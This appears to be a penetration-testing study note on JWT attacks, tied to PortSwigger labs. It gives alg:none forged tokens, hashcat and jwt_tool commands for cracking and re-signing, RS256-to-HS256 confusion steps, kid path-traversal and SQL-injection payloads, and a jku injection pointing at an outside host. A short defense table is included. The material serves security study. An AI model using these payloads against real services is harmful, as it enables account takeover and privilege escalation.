# 🎫 JWT Attacks
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app uses JSON Web Tokens for sessions/authorization and trusts them without proper signature verification.
>
> **FLOW:** DECODE → TAMPER CLAIMS → DEFEAT SIGNATURE (`alg:none` / weak secret / key confusion / jwk) → REPLAY
>
> **PRIMARY CHECKS:** `alg:none` · crack HS256 secret · RS256→HS256 confusion · `jwk`/`jku`/`kid` abuse
>
> **GOAL:** Forge a token (e.g. `admin:true`) the server accepts → privilege escalation / ATO.

---

## 🎯 OBJECTIVE

A JWT is `header.payload.signature`, base64url-encoded. The header and payload are **readable and editable** by anyone — only the signature stops tampering. Every JWT attack is a way to make the server accept a token whose claims you changed: disable the signature, crack it, or confuse the server about which key verifies it.

---

# 🔎 01 — RECON

> [!CHECK]
> Decode the token (`jwt.io`, or `echo <part> | base64 -d`). Note the `alg` (HS256 vs RS256), the claims (`sub`, `role`, `isAdmin`), and whether changing a byte of the signature still authenticates (→ signature not checked at all).

---

# 💥 02 — EXPLOITATION

## `alg: none`
> [!WHEN]
> Server accepts unsigned tokens. Set `alg` to `none` and drop the signature.
```json
{"alg":"none","typ":"JWT"}  .  {"sub":"administrator"}  .  (empty)
```

## Weak HMAC secret (HS256)
> [!WHEN]
> Symmetric signing with a guessable secret — crack it offline, then re-sign your tampered token.
```bash
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
# or
john jwt.txt --wordlist=jwt.secrets.list
# then forge with the recovered secret (jwt_tool / pyjwt)
```

## Algorithm confusion (RS256 → HS256)
> [!WHEN]
> Server verifies RS256 with a **public** key, but you make it verify **HS256** using that public key as the HMAC secret — which you have.
```text
1. Obtain the public key (/jwks.json, /.well-known, or derive from 2 tokens)
2. Change header alg: RS256 → HS256
3. Sign the tampered payload with HMAC using the public key PEM as the secret
```

## Header injection — `jwk` / `jku` / `kid`
```text
jwk  → embed your OWN public key in the header; server verifies against it
jku  → point to attacker-hosted JWKS URL with your key
kid  → path traversal / SQLi in the key-id lookup:
       "kid":"../../dev/null"  → sign with empty/null key
       "kid":"key' UNION SELECT 'secret'-- -"
```

> [!TIP]
> **jwt_tool** automates all of these: `python3 jwt_tool.py <token> -M at` (all attacks), `-X a` (alg:none), `-C -d wordlist` (crack).

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> A token with claims you edited (e.g. `"sub":"administrator"`) is accepted and grants the elevated access. Confirm the server actually honours the forged role, not just parses the token.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Verify signature + pin `alg` | Reject `none`; don't let the token pick the algorithm |
| Strong secrets (HS) / proper keys (RS) | Defeats cracking and confusion |
| Validate `jku`/`jwk`/`kid` | Allowlist key sources; never fetch attacker URLs |
| Check `exp`, `aud`, `iss` | Expiry + audience binding |

---

# ⚡ 05 — QUICK REFERENCE

| Attack | Key move |
|---|---|
| `alg:none` | header `alg:none`, empty signature |
| Weak HS secret | `hashcat -m 16500`, re-sign |
| RS256→HS256 | sign HS256 with the RSA **public** key |
| `jwk`/`jku` | embed/host your own key |
| `kid` | path traversal / SQLi in key lookup |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **The payload is attacker-editable; only the signature matters — so attack the signature.** First check if it's verified at all (flip a byte). Then try `alg:none`, crack a weak HS256 secret, or pull off RS256→HS256 confusion using the public key as the HMAC key. `jwt_tool` runs the whole playbook. The win is a token with claims you chose that the server trusts.

---

# 🧰 OPERATOR ARSENAL

### jwt_tool one-liners
```bash
python3 jwt_tool.py <JWT>                       # decode + info
python3 jwt_tool.py <JWT> -X a                  # alg:none
python3 jwt_tool.py <JWT> -C -d jwt.secrets.list # crack HS secret
python3 jwt_tool.py <JWT> -S hs256 -k public.pem # RS256→HS256 confusion
python3 jwt_tool.py <JWT> -I -pc role -pv admin  # tamper claim + re-sign
python3 jwt_tool.py <JWT> -X k -ju https://oast.site/jwks.json  # jku injection
```
### Crack a weak HS256 secret
```bash
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```
### Manual alg:none
```text
header  = base64url({"alg":"none","typ":"JWT"})
payload = base64url({"sub":"administrator"})
token   = header + "." + payload + "."          # trailing dot, empty sig
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Flipped a signature byte — is it even verified?
> - [ ] Tried `alg:none`
> - [ ] Cracked HS256 secret (hashcat 16500) and re-signed
> - [ ] RS256→HS256 confusion with the public key as HMAC secret
> - [ ] Abused `jwk`/`jku`/`kid` (traversal/SQLi in kid)
> - [ ] Confirmed forged `role`/`sub` is honoured by the server

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
